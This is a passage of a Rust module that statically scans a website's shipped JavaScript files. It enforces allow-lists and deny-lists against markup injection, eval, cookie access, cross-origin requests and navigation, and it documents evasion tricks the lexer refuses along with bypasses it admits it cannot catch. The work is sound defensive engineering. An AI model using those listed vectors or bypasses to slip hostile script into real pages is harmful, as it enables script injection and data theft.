//! What a script `cb` ships may do, pinned by a scan the tests run over each shipped script:
//! `research.js`, `lib.js` and `enhance.js`, each against its own row of [`SCRIPTS`] (a test
//! checks that these are exactly the `.js` files the site ships).
//!
//! The scan is a tripwire for edits, not a proof. What stops injected or hidden code at run
//! time is the Content-Security-Policy every page carries (`html::CSP`): only the site's own
//! script files run, nothing is evaluated from a string, no inline script, style or handler
//! in the markup applies (a script's own CSSOM edits do: see `WIN_MOVE`), and nothing is
//! loaded from or sent to another origin. The policy does NOT stop navigation: a script that
//! runs can still send the visitor elsewhere (`location`, a link it clicks), and it does not
//! limit what a script does to the page it is on (rewrite it, `alert`, set `window.name`).
//! Those are what this scan, the scripts' own run-time checks and review are for.
//!
//! The principle is allow-by-construction.
//! - **Globals are an allow-list.** Every identifier that is not a keyword, a member (after a
//!   `.`), an object key or a name the script declares is a global, and must be listed in the
//!   script's row ([`Expect::globals`], plus the [`BASE`] every script may use) together with
//!   the exact member path it reaches (`document.getElementById`, `Object.prototype.
//!   hasOwnProperty.call`, `navigator.clipboard.writeText`). Anything else reached from a
//!   global is refused, and so is an assignment to a global path the row does not mark
//!   writable. A name of the window's own ([`WINDOW_NAMES`], `on…`, its constructors: see
//!   [`is_window_name`]) is a global wherever it appears, declared or not, and declaring one
//!   is refused: `parent`, `top`, `name` or `status` never pass as locals.
//! - **The DOM goes through pinned helpers.** `el(tag, cls, text)` (and research's `svg`) are
//!   the only callers of `document.createElement(tag)` / `document.createElementNS(SVG, tag)`;
//!   each first checks `has(TAGS, tag)` at run time, and `TAGS` is one frozen literal whose
//!   names are in [`ALLOWED_TAGS`]. `el` is the only place a class is set, after checking it
//!   is plain words. `attr(e, key, value)` holds the only `setAttribute` call; it refuses a
//!   name not in the frozen `ATTRS` literal (names in [`ALLOWED_ATTRS`]) and sends every
//!   `href` through `safeUrl`. The words in [`PIN_WORDS`] may appear only inside the exact
//!   texts a row pins, each the number of times it says: this is also how the few navigation
//!   and storage calls a script needs are allowed (`location.replace(legacy)` right after
//!   `CB.legacyTarget`, `localStorage` under one key, `document.execCommand("copy")`,
//!   `removeAttribute` of one named attribute). The one inline style is pinned the same way:
//!   `style` and `setProperty` appear only in enhance.js's `WIN_MOVE`, which sets a dragged
//!   hub window's `--wx`/`--wy` to whole pixels (the CSP does not cover the CSSOM).
//! - **Every `/` in code is on a pinned line.** Outside strings and comments a `/` may appear
//!   only on a line whose whole text (leading whitespace trimmed) is one of the row's
//!   [`Expect::lines`], each the number of times it says: every regular expression and
//!   division the script has, each a line a reviewer can read and vouch for.
//! - Text goes in through `textContent`. A request is only one of the row's [`Expect::fetches`]
//!   spellings, a timer takes a function, and `querySelector(All)` takes one string literal.
//!
//! What remains a deny-list: the identifiers in [`FORBIDDEN`] (refused anywhere, as a
//! variable, member or key), the members in [`FORBIDDEN_MEMBERS`] (refused after a `.`, on
//! any object: the URL- and window-reaching properties of elements, documents and events,
//! which a local reaches without naming a global), a member read with a quoted key
//! (`a["onclick"]`), a call through a computed member (`a[k](…)`), an assignment to a
//! computed member of anything but the script's own plain maps, template literals, a
//! backslash outside a literal (an escape such as `\u0065val` spells an identifier the
//! matcher would not see), and URLs other than `https://github.com/…` (the SVG namespace
//! aside) or any `javascript:` in a literal.
//!
//! Before matching, comments are removed and the contents of string and regular-expression
//! literals are blanked (their text is checked separately), so a forbidden word in a comment
//! or a message does not fail, and a quoted key cannot hide a member.
//!
//! **What the lexer assumes, and why JavaScript cannot read the text differently.** The scan
//! is only as good as its split of the source into code, strings and comments, so the
//! scripts keep to a surface on which that split has one answer. Every construct in the
//! ECMAScript lexical grammar (with Annex B) that begins a comment or a literal, or changes
//! how the text after it is read, and what the scan does with it (tests in brackets):
//! - Hashbang `#!` at the start of the file (a comment to the end of the line): refused, as
//!   is any `#` in code ([`R_HASH`]; `a_hashbang_or_private_name_is_refused`, which prepends
//!   it to each script, also after a BOM, spaces or blank lines, where JavaScript reads no
//!   hashbang and fails to parse).
//! - Private names `#x`: refused with the hashbang ([`R_HASH`]; same test).
//! - `//` line comment: read as JavaScript does, to the end of the line
//!   (`comments_strings_and_comparisons_pass`).
//! - `/* … */` comment: as JavaScript does, to the next `*/`, across lines
//!   (`comments_strings_and_comparisons_pass`, `a_pinned_line_must_end_in_code`).
//! - HTML-like comments `<!--` and `-->` (Annex B; a line comment in a classic script):
//!   refused anywhere outside a string, in comments too ([`R_HTML_COMMENT`];
//!   `code_cannot_hide_from_the_lexer`).
//! - String literals `'…'` and `"…"`: as JavaScript does, but each must close on its own line
//!   ([`R_UNTERMINATED`]; `code_cannot_hide_from_the_lexer`). An escaped quote is skipped as
//!   JavaScript skips it. The only escapes allowed are `\"`, `\'`, `\\` and `\n`
//!   ([`R_ESCAPE`]; `the_scan_finds_each_forbidden_construct`): the literal checks read a
//!   string's text as written, so `\u0061`, `\x61` or `\/` would let a literal mean a word
//!   or URL that the checks do not see.
//! - Line continuation (a backslash before a line end, inside a string): refused
//!   ([`R_UNTERMINATED`]; `code_cannot_hide_from_the_lexer`).
//! - Template literals: refused ([`R_TEMPLATE`]; `the_scan_finds_each_forbidden_construct`).
//! - Regular-expression literals, divisions and `/=`: a `/` that opens no comment is refused
//!   ([`R_SLASH`]) except on a pinned line, where the reviewed text is lexed as a unit
//!   (`code_cannot_hide_from_the_lexer`, `the_scan_finds_each_forbidden_construct`,
//!   `a_pinned_line_must_end_in_code`, `every_pinned_line_appears_its_count`).
//! - Unicode escapes in identifiers (`\u0065`, `\u{65}`): refused, as is any backslash in
//!   code ([`R_BACKSLASH`]; `the_scan_finds_each_forbidden_construct`).
//! - Line terminators: `\n` as JavaScript; `\r`, U+2028 and U+2029 refused anywhere, strings
//!   and comments included ([`R_LINE`]; `code_cannot_hide_from_the_lexer`).
//! - White space other than space and tab (VT, FF, NBSP, U+FEFF/BOM, the Zs spaces) and
//!   non-ASCII identifiers: refused outside strings and comments, so code is printable
//!   ASCII and tabs only ([`R_CHAR`]; `code_cannot_hide_from_the_lexer`,
//!   `a_hashbang_or_private_name_is_refused`). A pinned line is matched after trimming only
//!   spaces and tabs (`a_nel_before_a_pinned_line_is_refused`).
//! - Numeric literals (`1e-9`, `0x1F`, `1_000`, `1n`, `.5`): read as JavaScript reads them;
//!   none can hold a quote, `/`, `#` or `\`, so none changes the state
//!   (`comments_strings_and_comparisons_pass`).
//! - Other punctuators (`?.`, `=>`, `...`, `**` …): none begins a comment or literal; `?.`
//!   ends in `.`, so a member after it is checked as one.
//! - The bytes themselves: code is ASCII, so any ASCII-compatible decoding (the pages are
//!   UTF-8) reads it the same; no byte of a non-ASCII character in a string or comment
//!   decodes to a line terminator in UTF-8 or windows-1252.
//!
//! Given those, the only ways to open or close a string or comment are a quote, `//`, `/*`
//! and `*/`, and the scan and JavaScript read each the same way: a quote outside a comment
//! opens a string that ends at the same quote on that line; `//` runs to the end of the
//! line; `/*` runs to the next `*/`; and no other character can change the state.
//!
//! Pinned lines are not skipped: every check (identifiers, forbidden words and members,
//! globals, pins) runs over them as over any line. Only one thing on them is taken on trust,
//! the reviewer's reading of each `/` as a regular expression or a division; a pinned line
//! is matched only where the line starts in code and must end in code, leaving no comment,
//! string or regular expression open ([`R_PINNED_LINE`]).
//!
//! What the scan cannot guarantee, in plain words:
//! - It is a hand-written lexer, not a JavaScript parser. The surface above is chosen so the
//!   two cannot disagree about strings and comments; that is an argument, not a proof, and
//!   it rests on the pinned lines having been read.
//! - It reads text; it does not run, scope or type-check the script. It cannot see what value
//!   flows into an allowed call, and its notion of a declared name ignores scope.
//! - A key built from literals at run time (`"ownerDoc" + "ument"`) read with a computed
//!   member (`e[k]`) reaches any property, and a computed read followed by `.call` reaches
//!   any function: such a chain on a DOM object can reach the document, the window or a
//!   navigation the deny-lists name. Only the CSP (for loading and evaluating) and review
//!   (for the rest) stand behind that.
//! - The member deny-list is incomplete by nature. An event listener on the window gets the
//!   window as `ev.target` / `ev.currentTarget`, and a node reaches its Document as
//!   `e.parentNode.parentNode…`; neither name is refused, as both are needed on elements.
//!
//! The run-time checks in `el`, `svg` and `attr` are what actually stop a data-derived element
//! or attribute name.
//!
//! Every message reads `<script>:<line>: [<rule>] …` (`<script>: [<rule>] …` when it is about
//! the whole file); the rule names are the `R_*` constants.

const R_BACKSLASH: &str = "backslash";
const R_TEMPLATE: &str = "template-literal";
const R_UNTERMINATED: &str = "unterminated-string";
const R_WORD: &str = "forbidden-word";
const R_MEMBER: &str = "forbidden-member";
const R_GLOBAL: &str = "global";
const R_DECLARE: &str = "declares-global";
const R_PIN: &str = "pinned";
const R_GUARD: &str = "guard";
const R_TIMER: &str = "timer";
const R_FETCH: &str = "fetch";
const R_SELECTOR: &str = "selector";
const R_OPEN: &str = "open";
const R_CONST: &str = "reassigned";
const R_BRACKET: &str = "bracket";
const R_TABLE: &str = "table";
const R_LITERAL: &str = "literal";
const R_ESCAPE: &str = "escape";
const R_PINNED_LINE: &str = "pinned-line";
const R_SLASH: &str = "slash";
const R_CHAR: &str = "character";
const R_HTML_COMMENT: &str = "html-comment";
const R_HASH: &str = "hash";
const R_LINE: &str = "line-terminator";

/// Identifiers no shipped script may use anywhere (variable, member or key), with why.
pub(crate) const FORBIDDEN: &[(&str, &str)] = &[
    ("innerHTML", "parses a string as markup"),
    ("outerHTML", "parses a string as markup"),
    ("insertAdjacentHTML", "parses a string as markup"),
    ("insertAdjacentElement", "places nodes outside the helpers"),
    ("createContextualFragment", "parses a string as markup"),
    ("DOMParser", "parses a string as markup"),
    ("setHTMLUnsafe", "parses a string as markup"),
    ("parseHTMLUnsafe", "parses a string as markup"),
    ("srcdoc", "parses a string as markup"),
    ("writeln", "parses a string as markup"),
    ("eval", "runs a string as code"),
    ("Function", "compiles a string as code"),
    ("setInterval", "a timer (use setTimeout(function …))"),
    ("setAttributeNS", "sets an attribute outside attr()"),
    ("removeAttributeNode", "edits attributes outside attr()"),
    (
        "removeAttributeNS",
        "removes an attribute outside the pinned removeAttribute",
    ),
    (
        "toggleAttribute",
        "adds or removes an attribute outside attr() and the pinned removeAttribute",
    ),
    ("setAttributeNode", "sets an attribute outside attr()"),
    (
        "getAttributeNode",
        "an attribute node's value can be set outside attr()",
    ),
    (
        "cssText",
        "an inline style (the stylesheet is the only style)",
    ),
    (
        "attributeStyleMap",
        "an inline style (the stylesheet is the only style)",
    ),
    ("classList", "a class outside el()"),
    ("cookie", "document.cookie"),
    ("domain", "document.domain"),
    ("import", "loads code"),
    ("importScripts", "loads code"),
    ("postMessage", "talks to another window"),
    ("XMLHttpRequest", "a request outside the pinned fetch"),
    ("WebSocket", "a connection to another origin"),
    ("EventSource", "a connection to another origin"),
    ("sendBeacon", "a request outside the pinned fetch"),
    ("Audio", "a request to any URL"),
    ("Worker", "loads code"),
    ("SharedWorker", "loads code"),
    ("globalThis", "reaches the global object by another name"),
    ("self", "reaches the global object by another name"),
    ("constructor", "reaches Function through a prototype"),
    ("__proto__", "rewrites a prototype"),
    ("defineProperty", "rewrites an object's behaviour"),
    ("setPrototypeOf", "rewrites a prototype"),
    (
        "getOwnPropertyDescriptor",
        "reaches a function by a string key",
    ),
    ("Reflect", "reaches a property by a string key"),
    ("Proxy", "intercepts property access"),
    ("pushState", "changes the address to any URL"),
    ("navigation", "the Navigation API: goes to any URL"),
    ("navigate", "goes to any URL"),
    (
        "assign",
        "location.assign on a location reached another way",
    ),
];

/// Members no shipped script may use on any object (after a `.`), with why: they reach a URL
/// outside `attr()`, or another document or window, from a local the global allow-list
/// cannot see. `.on<lowercase>` handlers are refused as well. `.parent` is not listed (it is a
/// data field in research.js); `window.parent` is refused by the global allow-list.
pub(crate) const FORBIDDEN_MEMBERS: &[(&str, &str)] = &[
    ("href", "a URL outside attr()"),
    ("src", "a URL outside attr()"),
    ("action", "a URL outside attr()"),
    ("formAction", "a URL outside attr()"),
    ("hostname", "a URL part outside attr()"),
    ("host", "a URL part outside attr()"),
    ("protocol", "a URL part outside attr()"),
    ("ping", "a URL outside attr()"),
    (
        "attributes",
        "an attribute's value can be set outside attr()",
    ),
    ("write", "parses a string as markup"),
    ("document", "reaches a document from an object"),
    ("window", "reaches a window from an object"),
    ("ownerDocument", "reaches the document from a node"),
    ("getRootNode", "reaches the document from a node"),
    ("defaultView", "reaches the window from a document"),
    ("contentWindow", "reaches another window"),
    ("contentDocument", "reaches another document"),
    ("opener", "reaches another window"),
    ("top", "reaches another window"),
    ("frames", "reaches another window"),
    ("view", "reaches the window from an event"),
    ("composedPath", "lists the window among an event's targets"),
    ("srcElement", "an event's target, which may be the window"),
    ("source", "a message event's sending window"),
];

/// Words that may appear only inside the exact texts a script's row pins (see
/// [`Expect::pins`]); a script whose row pins none of a word's texts may not use it at all.
const PIN_WORDS: &[&str] = &[
    "setAttribute",
    "createElement",
    "createElementNS",
    "className",
    "ATTRS",
    "TAGS",
    "execCommand",
    "location",
    "history",
    "replaceState",
    "localStorage",
    "sessionStorage",
    "removeAttribute",
    "style",
    "setProperty",
];

/// Element names a script's `TAGS` table may list.
pub(crate) const ALLOWED_TAGS: &[&str] = &[
    "a", "bdi", "button", "code", "dd", "details", "dialog", "div", "dl", "dt", "em", "h2", "h3",
    "h4", "input", "label", "li", "ol", "option", "p", "pre", "section", "select", "small", "span",
    "strong", "summary", "table", "tbody", "td", "th", "thead", "time", "tr", "ul", "svg", "g",
    "line", "circle", "rect", "path", "polyline", "text", "title",
];

/// Attribute names a script's `ATTRS` table may list; `aria-*` and `data-*` are also allowed.
/// No `on*` handler, no `style`, no URL attribute but `href` (which `attr` checks).
pub(crate) const ALLOWED_ATTRS: &[&str] = &[
    "class",
    "id",
    "type",
    "role",
    "tabindex",
    "for",
    "value",
    "href",
    "rel",
    "download",
    "scope",
    "title",
    "hidden",
    "viewBox",
    "width",
    "height",
    "x",
    "y",
    "x1",
    "x2",
    "y1",
    "y2",
    "cx",
    "cy",
    "r",
    "d",
    "points",
    "text-anchor",
    "transform",
    "visibility",
];

/// A global and the member paths a script may reach from it: `""` the global itself (a call,
/// `typeof`, a test), `"a.b"` exactly that path (read or called), `"a.b ="` that path
/// assigned, `"*"` any path.
type Global = (&'static str, &'static [&'static str]);

/// Globals every script may use.
const BASE: &[Global] = &[
    (
        "Object",
        &["freeze", "create", "keys", "prototype.hasOwnProperty.call"],
    ),
    ("Array", &["isArray", "prototype.forEach.call"]),
    ("JSON", &["parse"]),
    ("Math", &["*"]),
    ("Number", &["", "isInteger"]),
    ("String", &[""]),
    ("Date", &["", "now", "parse"]),
    ("Error", &[""]),
    ("isFinite", &[""]),
    ("isNaN", &[""]),
    ("encodeURIComponent", &[""]),
    ("decodeURIComponent", &[""]),
];

/// Names of the window's own properties (and the JavaScript built-ins), lower-case ones listed
/// here and the rest by [`is_window_name`]'s patterns. Each is a GLOBAL wherever it appears:
/// a script may not declare one, and a use must be on the script's allow-list. So `parent`,
/// `top`, `name` or `status` never pass as locals. Assembled from node's
/// `Object.getOwnPropertyNames(globalThis)` (its Node-only modules and `require`/`module`/
/// `process`/`Buffer` left out, as no browser has them) and the browser `Window` members.
const WINDOW_NAMES: &[&str] = &[
    // the window and its other names
    "window",
    "self",
    "globalThis",
    "parent",
    "top",
    "frames",
    "opener",
    "frameElement",
    "length",
    "closed",
    "name",
    "status",
    "origin",
    "event",
    "external",
    "navigation",
    "clientInformation",
    "chrome",
    // objects it holds
    "document",
    "location",
    "history",
    "navigator",
    "localStorage",
    "sessionStorage",
    "indexedDB",
    "caches",
    "cookieStore",
    "crypto",
    "performance",
    "screen",
    "visualViewport",
    "customElements",
    "speechSynthesis",
    "trustedTypes",
    "scheduler",
    "launchQueue",
    "documentPictureInPicture",
    "sharedStorage",
    "fence",
    "styleMedia",
    "console",
    "locationbar",
    "menubar",
    "personalbar",
    "scrollbars",
    "statusbar",
    "toolbar",
    // its numbers and flags
    "innerWidth",
    "innerHeight",
    "outerWidth",
    "outerHeight",
    "scrollX",
    "scrollY",
    "pageXOffset",
    "pageYOffset",
    "screenX",
    "screenY",
    "screenLeft",
    "screenTop",
    "devicePixelRatio",
    "isSecureContext",
    "crossOriginIsolated",
    "originAgentCluster",
    "credentialless",
    "defaultStatus",
    "offscreenBuffering",
    // its functions
    "alert",
    "confirm",
    "prompt",
    "print",
    "open",
    "close",
    "stop",
    "focus",
    "blur",
    "postMessage",
    "requestAnimationFrame",
    "cancelAnimationFrame",
    "requestIdleCallback",
    "cancelIdleCallback",
    "getComputedStyle",
    "getSelection",
    "matchMedia",
    "moveBy",
    "moveTo",
    "resizeBy",
    "resizeTo",
    "scroll",
    "scrollBy",
    "scrollTo",
    "find",
    "queueMicrotask",
    "setTimeout",
    "clearTimeout",
    "setInterval",
    "clearInterval",
    "atob",
    "btoa",
    "fetch",
    "createImageBitmap",
    "structuredClone",
    "reportError",
    "showOpenFilePicker",
    "showSaveFilePicker",
    "showDirectoryPicker",
    "getScreenDetails",
    "queryLocalFonts",
    "webkitRequestAnimationFrame",
    "webkitCancelAnimationFrame",
    // JavaScript's global functions and values
    "eval",
    "escape",
    "unescape",
    "isFinite",
    "isNaN",
    "parseFloat",
    "parseInt",
    "decodeURI",
    "decodeURIComponent",
    "encodeURI",
    "encodeURIComponent",
];

/// Whether `w` names a property of the window: [`WINDOW_NAMES`], an `on…` event handler, or
/// an upper-case name (every constructor the window holds, `Image`, `Option`, `Audio`,
/// `Document`, `HTMLElement` …, is one) that is not a script's own constant. A script's own
/// upper-case names are constants written in capitals and underscores (`ROOT`, `ATTRS`,
/// `OUTCOME_LABELS`) or one capital (`R`); no window property is spelled so.
fn is_window_name(w: &str) -> bool {
    let constant = w
        .bytes()
        .all(|b| b.is_ascii_uppercase() || b.is_ascii_digit() || b == b'_');
    let handler =
        w.len() > 2 && w.starts_with("on") && w[2..].bytes().all(|b| b.is_ascii_lowercase());
    WINDOW_NAMES.contains(&w)
        || handler
        || (w.as_bytes().first().is_some_and(u8::is_ascii_uppercase) && !constant)
}

/// Words that are never globals.
const KEYWORDS: &[&str] = &[
    "break",
    "case",
    "catch",
    "const",
    "continue",
    "default",
    "delete",
    "do",
    "else",
    "false",
    "finally",
    "for",
    "function",
    "if",
    "in",
    "instanceof",
    "let",
    "new",
    "null",
    "of",
    "return",
    "switch",
    "throw",
    "true",
    "try",
    "typeof",
    "var",
    "void",
    "while",
    "arguments",
    "undefined",
    "NaN",
    "Infinity",
];

/// What one shipped script may do.
pub(crate) struct Expect {
    pub name: &'static str,
    /// Globals beyond [`BASE`], each with the member paths it may reach.
    globals: &'static [Global],
    /// `(word, exact text, count)`: each appearance of a [`PIN_WORDS`] word must sit inside one
    /// of its texts, and each text appears exactly `count` times (`None`: any number).
    pins: &'static [(&'static str, &'static str, Option<usize>)],
    /// Text (comments removed) the script must contain.
    guards: &'static [&'static str],
    /// The only lines (leading whitespace trimmed) on which a `/` may appear outside a string
    /// or comment, each with how many times it appears: every regular expression and division
    /// the script has.
    lines: &'static [(&'static str, usize)],
    /// The only `fetch` spellings, besides `typeof fetch`.
    fetches: &'static [&'static str],
    /// Whether the script has the `ATTRS` / `TAGS` tables (and so its own DOM helpers).
    tables: bool,
    /// The script's own plain maps: the only objects a computed member may be assigned on.
    data_maps: &'static [&'static str],
    /// Names assigned only by their one `var`.
    consts: &'static [&'static str],
}

/// The pins and guards of the DOM helpers `el`/`attr` (shared by research.js and enhance.js).
const HELPER_GUARDS: &[&str] = &[
    "var ATTRS = Object.freeze({",
    "var TAGS = Object.freeze({",
    "if (!has(ATTRS, key)) throw",
    "if (key === \"href\") {",
    "value = safeUrl(value);",
    "if (!has(TAGS, tag)) throw",
    "if (!/^[a-z][a-z0-9 -]*$/.test(cls)) throw",
];

pub(crate) const RESEARCH_JS: Expect = Expect {
    name: "research.js",
    globals: &[
        (
            "document",
            &[
                "getElementById",
                "body.getAttribute",
                "body.appendChild",
                "createElement",
                "createElementNS",
                "createTextNode",
            ],
        ),
        ("window", &["innerWidth", "addEventListener", "matchMedia"]),
        ("matchMedia", &[""]),
        ("setTimeout", &[""]),
        ("clearTimeout", &[""]),
        ("fetch", &[""]),
    ],
    pins: &[
        ("setAttribute", "e.setAttribute(key, value)", Some(1)),
        ("createElement", "document.createElement(tag)", Some(1)),
        (
            "createElementNS",
            "document.createElementNS(SVG, tag)",
            Some(1),
        ),
        ("className", "e.className = cls", Some(1)),
        ("ATTRS", "has(ATTRS, key)", Some(1)),
        ("TAGS", "has(TAGS, tag)", Some(2)),
        (
            "removeAttribute",
            "n.removeAttribute(\"aria-current\")",
            Some(1),
        ),
        (
            "removeAttribute",
            "dialog.removeAttribute(\"open\")",
            Some(1),
        ),
    ],
    guards: HELPER_GUARDS,
    lines: &[
        (r#"var ROOT = /^(\.\.\/)*$/.test(root) ? root : "";"#, 1),
        (
            r#"if (u.indexOf("https://github.com/") === 0) return /^https:\/\/github\.com\/[A-Za-z0-9._~\/-]*$/.test(u) ? u : null;"#,
            1,
        ),
        (r#"var up = /^(\.\.\/)*/.exec(u)[0];"#, 1),
        (
            r#"return /^[A-Za-z0-9_-][A-Za-z0-9._-]*(\/[A-Za-z0-9_-][A-Za-z0-9._-]*)*$/.test(rest) ? u : null;"#,
            1,
        ),
        (
            r#"if (!/^[a-z][a-z0-9 -]*$/.test(cls)) throw new Error("class not allowed");"#,
            1,
        ),
        (r#"return t.replace(/-/g, "−");"#, 1),
        (
            r#"var raw = (hi - lo) / n, mag = Math.pow(10, Math.floor(Math.log(raw) / Math.LN10));"#,
            1,
        ),
        (
            r#"for (var t = Math.ceil(lo / step - 1e-9) * step; t <= hi + step * 1e-9 && out.length < 50; t += step) out.push(Math.abs(t) < step * 1e-9 ? 0 : t);"#,
            1,
        ),
        (
            r#"function X(v) { return m.l + (v - xe[0]) / (xe[1] - xe[0]) * (W - m.l - m.r); }"#,
            1,
        ),
        (
            r#"function Y(v) { return H - m.b - (v - ye[0]) / (ye[1] - ye[0]) * (H - m.t - m.b); }"#,
            1,
        ),
        (
            r#"return /^diffs\/[A-Za-z0-9._-]+\/[A-Za-z0-9._-]+\.patch$/.test(p) && p.indexOf("..") < 0 ? p : null;"#,
            1,
        ),
        (
            r#"text.replace(/\n$/, "").split("\n").forEach(function (line) {"#,
            1,
        ),
        (r#"if (/^diff --git /.test(line)) {"#, 1),
        (r#"var m = /^diff --git a\/(.*) b\/(.*)$/.exec(line);"#, 1),
        (
            r#"if (/^(--- |\+\+\+ |index )/.test(line)) return; // the file header says it"#,
            1,
        ),
        (
            r#"if (/^(new file|deleted file|similarity|rename |old mode|new mode|Binary )/.test(line) || line.charAt(0) === "[") cls += " dl-meta";"#,
            1,
        ),
    ],
    fetches: &["fetch(ROOT + diffPath(path))"],
    tables: true,
    data_maps: &["R", "slots", "out", "kids", "seen"],
    consts: &["ROOT"],
};

/// The one legacy redirect: to the target `CB.legacyTarget` checked, on the same line.
const LEGACY_REDIRECT: &str = "var legacy = CB.legacyTarget(location.hash, slugs); \
                               if (legacy !== null) location.replace(legacy);";
const THEME_GET: &str = "localStorage.getItem(\"cb-theme\")";
const THEME_SET: &str = "localStorage.setItem(\"cb-theme\", t)";
const COPY_FALLBACK: &str = "document.execCommand(\"copy\")";
/// The system theme: `<html>` loses its `data-theme`.
const THEME_SYSTEM: &str = "html.removeAttribute(\"data-theme\")";
/// A click outside or Escape closes the header's menu: only its `open` goes.
const MENU_CLOSE: &str = "m.removeAttribute(\"open\")";
/// The one inline style: a hub window dragged by its title bar takes its offset as two
/// custom properties (`--wx`, `--wy`, read only by aero.css's `translate`), each a whole
/// number of pixels from `CB.winClamp`.
const WIN_MOVE: &str = "w.style.setProperty(\"--wx\", (wx = CB.winClamp(x, lx, hx)) + \"px\"); \
                        w.style.setProperty(\"--wy\", (wy = CB.winClamp(y, ly, hy)) + \"px\");";

pub(crate) const ENHANCE_JS: Expect = Expect {
    name: "enhance.js",
    globals: &[
        (
            "CB",
            &[
                "",
                "relTime",
                "legacyTarget",
                "safeGithubUrl",
                "prUrl",
                "prsFor",
                "winNext",
                "winClamp",
            ],
        ),
        (
            "document",
            &[
                "getElementById",
                "body.getAttribute",
                "documentElement",
                "querySelector",
                "querySelectorAll",
                "createElement",
                "createTextNode",
                "createRange",
                "execCommand",
                "addEventListener",
            ],
        ),
        ("window", &["addEventListener", "getSelection"]),
        ("matchMedia", &[""]),
        ("location", &["hash", "replace"]),
        ("localStorage", &["getItem", "setItem"]),
        ("navigator", &["clipboard", "clipboard.writeText"]),
        ("setTimeout", &[""]),
        ("clearTimeout", &[""]),
        ("fetch", &[""]),
    ],
    pins: &[
        ("setAttribute", "e.setAttribute(key, value)", Some(1)),
        ("createElement", "document.createElement(tag)", Some(1)),
        ("className", "e.className = cls", Some(1)),
        ("ATTRS", "has(ATTRS, key)", Some(1)),
        ("TAGS", "has(TAGS, tag)", Some(1)),
        ("location", "location.hash", None),
        ("location", LEGACY_REDIRECT, Some(1)),
        ("localStorage", THEME_GET, Some(1)),
        ("localStorage", THEME_SET, Some(1)),
        ("execCommand", COPY_FALLBACK, Some(1)),
        ("removeAttribute", THEME_SYSTEM, Some(1)),
        ("removeAttribute", MENU_CLOSE, Some(1)),
        ("style", WIN_MOVE, Some(1)),
        ("setProperty", WIN_MOVE, Some(1)),
    ],
    guards: HELPER_GUARDS,
    lines: &[
        (r#"var ROOT = /^(\.\.\/)*$/.test(root) ? root : "";"#, 1),
        (
            r#"if (!/^[a-z][a-z0-9 -]*$/.test(cls)) throw new Error("class not allowed");"#,
            1,
        ),
        (
            r#"var m = /^([a-z0-9-]+)\/index\.html$/.exec(a.getAttribute("href") || "");"#,
            1,
        ),
        (
            r#"if (!/^[a-z0-9-]+$/.test(slug) || typeof fetch !== "function") return;"#,
            1,
        ),
    ],
    fetches: &["fetch(ROOT + \"state.json\", { cache: \"no-store\" })"],
    tables: true,
    data_maps: &[],
    consts: &["ROOT"],
};

pub(crate) const LIB_JS: Expect = Expect {
    name: "lib.js",
    globals: &[
        ("module", &["", "exports", "exports ="]),
        ("window", &["CB ="]),
    ],
    pins: &[],
    guards: &["var CB = Object.freeze({"],
    lines: &[
        (r#"var SLUG = /^[a-z0-9](?:[a-z0-9-]{0,62}[a-z0-9])?$/;"#, 1),
        (
            r#"var REPO = /^[A-Za-z0-9-]{1,39}\/(?!\.\.?$)[A-Za-z0-9._-]{1,100}$/;"#,
            1,
        ),
        (
            r#"if (typeof iso !== "string" || !/^\d{4}-\d\d-\d\dT/.test(iso)) return "";"#,
            1,
        ),
        (r#"var s = (nowMs - t) / 1000;"#, 1),
        (
            r#"var min = Math.round(s / 60), hours = Math.round(s / 3600), days = Math.round(s / 86400);"#,
            1,
        ),
        (
            r#"return typeof u === "string" && /^https:\/\/github\.com\/[A-Za-z0-9._~\/-]*$/.test(u) ? u : null;"#,
            1,
        ),
        (
            r#"return /^[1-9][0-9]{0,9}$/.test(String(n)) ? head + n : null;"#,
            1,
        ),
    ],
    fetches: &[],
    tables: false,
    data_maps: &[],
    consts: &["CB"],
};

/// Every shipped script with its row.
pub(crate) const SCRIPTS: &[(&Expect, &str)] = &[
    (&RESEARCH_JS, super::RESEARCH),
    (&ENHANCE_JS, super::ENHANCE),
    (&LIB_JS, super::LIB),
];

/// `bad`'s place for a problem about the whole file.
const WHOLE: usize = usize::MAX;

/// The SVG namespace: the one `http://` literal a script may hold.
const SVG_NS: &str = "http://www.w3.org/2000/svg";

/// A script with comments removed (`plain`) and, in `blank`, string and regex contents (and
/// regex flags) replaced by spaces as well; both the same length as the source. `literals`
/// holds each string and regex literal's text and where it starts.
struct Lexed {
    plain: Vec<u8>,
    blank: Vec<u8>,
    literals: Vec<(usize, String)>,
    /// How many times each of the row's pinned lines appears.
    line_counts: Vec<usize>,
    problems: Vec<(Option<usize>, &'static str, String)>,
}

fn is_ident(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_' || b == b'$'
}

/// Whether a pinned text found at `at` starts there: not inside a longer name (`nw.style` for
/// `w.style`) nor as a member of something else (`o.w.style`).
fn pin_starts_at(plain: &str, at: usize) -> bool {
    at == 0 || !matches!(plain.as_bytes()[at - 1], c if is_ident(c) || c == b'.')
}

/// Lexes `src` line by line under the assumptions in the module doc. A line whose text
/// (leading whitespace trimmed) is one of `pinned` is read as a unit, its regular expressions
/// found by a simple rule that only has to be right for that exact, reviewed text; it must
/// end in code. On every other line a `/` that does not open a comment is refused.
fn lex(src: &str, pinned: &[(&str, usize)]) -> Lexed {
    let s = src.as_bytes();
    let mut lx = Lexed {
        plain: s.to_vec(),
        blank: s.to_vec(),
        literals: Vec::new(),
        line_counts: vec![0; pinned.len()],
        problems: Vec::new(),
    };
    for (at, c) in src.char_indices() {
        if matches!(c, '\u{2028}' | '\u{2029}' | '\r') {
            lx.problems.push((
                Some(at),
                R_LINE,
                format!("{c:?}: a line terminator this lexer does not treat as one"),
            ));
        }
    }
    let mut in_block = false;
    let mut start = 0;
    for line in src.split('\n') {
        let end = start + line.len();
        // Only the white space this lexer allows in code: a `trim_start` would also drop
        // characters (NEL, NBSP …) that JavaScript does not accept there.
        let body = line.trim_start_matches([' ', '\t']);
        let k = if in_block {
            None
        } else {
            pinned.iter().position(|(t, _)| *t == body)
        };
        if let Some(k) = k {
            lx.line_counts[k] += 1;
            let from = end - body.len();
            if lex_line(s, &mut lx, from, end, true, &mut in_block) || in_block {
                lx.problems.push((
                    Some(from),
                    R_PINNED_LINE,
                    "a pinned line that does not end in code".into(),
                ));
                in_block = false;
            }
        } else {
            lex_line(s, &mut lx, start, end, false, &mut in_block);
        }
        start = end + 1;
    }
    if in_block {
        lx.problems
            .push((None, R_UNTERMINATED, "an unterminated comment".into()));
    }
    lx
}

/// Lexes `s[from..to]`, one line, starting inside a block comment if `in_block` (and leaving
